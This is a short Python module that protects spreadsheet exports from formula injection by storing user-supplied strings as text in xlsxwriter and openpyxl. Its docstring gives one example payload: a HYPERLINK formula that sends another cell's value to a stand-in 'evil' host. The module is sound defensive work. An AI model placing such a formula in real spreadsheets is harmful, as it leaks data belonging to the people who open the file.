"""Keep user-supplied text out of spreadsheet formulas.

Spreadsheet programs evaluate cells holding formulas when a workbook is
opened, so a value like ``=HYPERLINK("https://evil/?"&T3, "Details")`` stored
by an anonymous form could leak other rows to whoever opens the export. Both
writer libraries turn strings starting with ``=`` into formulas by default;
these helpers store such values as plain text instead, unchanged.
"""

# xlsxwriter's ``Workbook.write()`` otherwise writes strings starting with
# ``=`` as formulas and strings that look like URLs as hyperlinks.
XLSXWRITER_OPTIONS = {"strings_to_formulas": False, "strings_to_urls": False}


def set_text(sheet, coordinate, value):
    """Write ``value`` into an openpyxl ``sheet`` as text, never as a formula."""
    cell = sheet[coordinate]
    cell.value = value
    cell.data_type = "s"
